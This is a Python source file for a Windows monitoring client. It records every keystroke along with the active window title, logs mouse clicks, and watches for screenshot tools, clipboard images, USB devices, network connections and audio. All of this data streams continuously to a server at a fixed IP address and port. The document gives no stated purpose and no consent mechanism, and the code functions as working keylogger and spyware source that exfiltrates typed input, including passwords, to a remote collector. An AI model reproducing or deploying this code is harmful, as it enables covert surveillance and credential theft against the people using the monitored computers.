import socket
import json
import time
import threading
from datetime import datetime
from pynput import keyboard, mouse
import win32gui
import psutil
import socket as sk
import uuid

# SCREEN / DEVICE
import pythoncom
import wmi
import win32clipboard

# SOUND
from pycaw.pycaw import AudioUtilities, IAudioSessionControl2
import comtypes

# ================= CONFIG =================

SERVER_IP = "192.168.1.22"
SERVER_PORT = 9000

CLIENT_ID = sk.gethostname() + "_" + str(uuid.getnode())

sock = None
typed_buffer = ""
last_sent_time = time.time()


# ================= CONNECTION =================

def connect():
    global sock
    while True:
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.connect((SERVER_IP, SERVER_PORT))
            print("✅ Connected to server")
            break
        except Exception as e:
            print("❌ Retry connection...", e)
            time.sleep(5)


# ================= SEND =================

def send_packet(data):
    global sock
    try:
        msg = json.dumps(data).encode()
        sock.sendall(len(msg).to_bytes(4, "big"))
        sock.sendall(msg)
    except Exception as e:
        print("Send failed, reconnecting...", e)
        connect()


# ================= WINDOW =================

def get_active_window():
    try:
        return win32gui.GetWindowText(win32gui.GetForegroundWindow())
    except:
        return "Unknown"


# ================= KEYBOARD =================

def on_key_press(key):
    global typed_buffer

    char = ""

    try:
        char = key.char
    except:
        if key == keyboard.Key.space:
            char = " "
        elif key == keyboard.Key.enter:
            char = "\n"
        elif key == keyboard.Key.backspace:
            typed_buffer = typed_buffer[:-1]
            char = "[BACKSPACE]"
        else:
            return

    typed_buffer += char

    send_packet({
        "type": "keylog",
        "client_id": CLIENT_ID,
        "time": str(datetime.now()),
        "key": char,
        "window": get_active_window()
    })


def auto_send():
    global typed_buffer, last_sent_time

    while True:
        if typed_buffer.strip():
            if time.time() - last_sent_time > 3:
                send_packet({
                    "type": "keylog",
                    "client_id": CLIENT_ID,
                    "time": str(datetime.now()),
                    "key": typed_buffer,
                    "window": get_active_window()
                })
                typed_buffer = ""
                last_sent_time = time.time()

        time.sleep(1)


# ================= MOUSE =================

def on_click(x, y, button, pressed):
    if pressed:
        send_packet({
            "type": "mouse",
            "client_id": CLIENT_ID,
            "time": str(datetime.now()),
            "x": x,
            "y": y,
            "button": str(button),
            "window": get_active_window()
        })


# ================= SCREEN (WMI) =================

def monitor_screen_wmi():
    pythoncom.CoInitialize()
    c = wmi.WMI()

    watcher = c.Win32_Process.watch_for("creation")

    suspicious = [
        "snippingtool.exe",
        "screenclippinghost.exe",
        "obs64.exe",
        "obs32.exe"
    ]

    while True:
        try:
            proc = watcher()
            name = proc.Caption.lower()

            if name in suspicious:
                print("📸 SCREEN DETECTED:", name)

                send_packet({
                    "type": "screen",
                    "client_id": CLIENT_ID,
                    "time": str(datetime.now()),
                    "app": name,
                    "event": "Screenshot / Recording Detected"
                })

        except Exception as e:
            print("WMI Error:", e)


# ================= SCREEN (CLIPBOARD) =================

def monitor_clipboard():
    last_data = None

    while True:
        try:
            win32clipboard.OpenClipboard()

            if win32clipboard.IsClipboardFormatAvailable(win32clipboard.CF_BITMAP):
                data = win32clipboard.GetClipboardData()

                if data != last_data:
                    last_data = data

                    print("📸 SCREEN (Clipboard)")

                    send_packet({
                        "type": "screen",
                        "client_id": CLIENT_ID,
                        "time": str(datetime.now()),
                        "app": "Clipboard",
                        "event": "Screenshot Copied"
                    })

            win32clipboard.CloseClipboard()

        except:
            pass

        time.sleep(2)


# ================= DEVICE =================

def monitor_device():
    pythoncom.CoInitialize()
    c = wmi.WMI()

    watcher = c.watch_for(notification_type="Creation",
                          wmi_class="Win32_USBControllerDevice")

    while True:
        try:
            usb = watcher()

            send_packet({
                "type": "device",
                "client_id": CLIENT_ID,
                "time": str(datetime.now()),
                "device_name": str(usb.Dependent),
                "event": "USB Connected"
            })

        except:
            pass


# ================= NETWORK =================

def monitor_network():
    while True:
        try:
            for conn in psutil.net_connections(kind='inet'):
                if conn.pid and conn.raddr:
                    proc = psutil.Process(conn.pid)

                    send_packet({
                        "type": "network",
                        "client_id": CLIENT_ID,
                        "time": str(datetime.now()),
                        "app": proc.name(),
                        "remote_ip": conn.raddr.ip,
                        "port": conn.raddr.port
                    })
        except:
            pass

        time.sleep(10)


# ================= SOUND (FIXED) =================

def monitor_sound():
    import comtypes
    from pycaw.pycaw import AudioUtilities

    comtypes.CoInitialize()

    while True:
        try:
            sessions = AudioUtilities.GetAllSessions()
            active_apps = []

            current_window = get_active_window()

            for session in sessions:
                if session.Process:
                    name = session.Process.name()

                    if name.lower() not in ["system sounds", "audiodg.exe"]:
                        
                        # attach window context
                        if current_window:
                            app_name = f"{current_window} | {name}"
                        else:
                            app_name = name

                        active_apps.append(app_name)

            if active_apps:
                active_apps = list(set(active_apps))

                print("🔊 SOUND DETECTED:", active_apps)

                send_packet({
                    "type": "sound",
                    "client_id": CLIENT_ID,
                    "time": str(datetime.now()),
                    "app": ", ".join(active_apps),
                    "status": "Detected"
                })

        except Exception as e:
            print("Sound error:", e)

        time.sleep(5)

# ================= START =================

def start():
    connect()

    keyboard.Listener(on_press=on_key_press).start()
    mouse.Listener(on_click=on_click).start()

    threading.Thread(target=auto_send, daemon=True).start()
    threading.Thread(target=monitor_screen_wmi, daemon=True).start()
    threading.Thread(target=monitor_clipboard, daemon=True).start()
    threading.Thread(target=monitor_device, daemon=True).start()
    threading.Thread(target=monitor_network, daemon=True).start()
    threading.Thread(target=monitor_sound, daemon=True).start()

    while True:
        time.sleep(10)


if __name__ == "__main__":
    start()
